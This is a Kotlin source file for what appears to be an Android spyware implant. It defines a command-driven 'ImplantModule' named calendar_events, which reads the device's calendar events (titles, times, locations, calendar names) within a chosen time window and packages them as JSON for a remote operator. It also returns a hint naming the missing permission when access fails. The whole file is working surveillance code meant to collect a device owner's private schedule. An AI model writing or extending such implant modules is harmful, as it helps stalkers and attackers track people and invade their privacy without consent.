package com.platform.agent.modules

import android.content.Context
import android.provider.CalendarContract
import org.json.JSONArray
import org.json.JSONObject

object CalendarEventsModule : ImplantModule {
    override val commandName = "calendar_events"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val limit = params.optInt("limit", 30).coerceIn(1, 200)
            val now = System.currentTimeMillis()
            val windowMs = params.optLong("window_days", 14L).coerceIn(1L, 90L) * 24L * 3600L * 1000L
            val start = now - windowMs / 4
            val end = now + windowMs
            val arr = JSONArray()
            val projection = arrayOf(
                CalendarContract.Events._ID,
                CalendarContract.Events.TITLE,
                CalendarContract.Events.DTSTART,
                CalendarContract.Events.DTEND,
                CalendarContract.Events.EVENT_LOCATION,
                CalendarContract.Events.CALENDAR_DISPLAY_NAME
            )
            context.contentResolver.query(
                CalendarContract.Events.CONTENT_URI,
                projection,
                "${CalendarContract.Events.DTSTART}>=? AND ${CalendarContract.Events.DTSTART}<=?",
                arrayOf(start.toString(), end.toString()),
                "${CalendarContract.Events.DTSTART} ASC"
            )?.use { c ->
                var n = 0
                val iId = c.getColumnIndex(CalendarContract.Events._ID)
                val iTitle = c.getColumnIndex(CalendarContract.Events.TITLE)
                val iStart = c.getColumnIndex(CalendarContract.Events.DTSTART)
                val iEnd = c.getColumnIndex(CalendarContract.Events.DTEND)
                val iLoc = c.getColumnIndex(CalendarContract.Events.EVENT_LOCATION)
                val iCal = c.getColumnIndex(CalendarContract.Events.CALENDAR_DISPLAY_NAME)
                while (c.moveToNext() && n < limit) {
                    arr.put(
                        JSONObject()
                            .put("id", if (iId >= 0) c.getLong(iId) else n)
                            .put("title", if (iTitle >= 0) c.getString(iTitle) ?: "" else "")
                            .put("start", if (iStart >= 0) c.getLong(iStart) else 0)
                            .put("end", if (iEnd >= 0) c.getLong(iEnd) else 0)
                            .put("location", if (iLoc >= 0) c.getString(iLoc) ?: "" else "")
                            .put("calendar", if (iCal >= 0) c.getString(iCal) ?: "" else "")
                    )
                    n++
                }
            }
            JSONObject().put("ok", true).put("count", arr.length()).put("events", arr)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "permission_denied").put("hint", "READ_CALENDAR")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "calendar_failed")
        }
    }
}
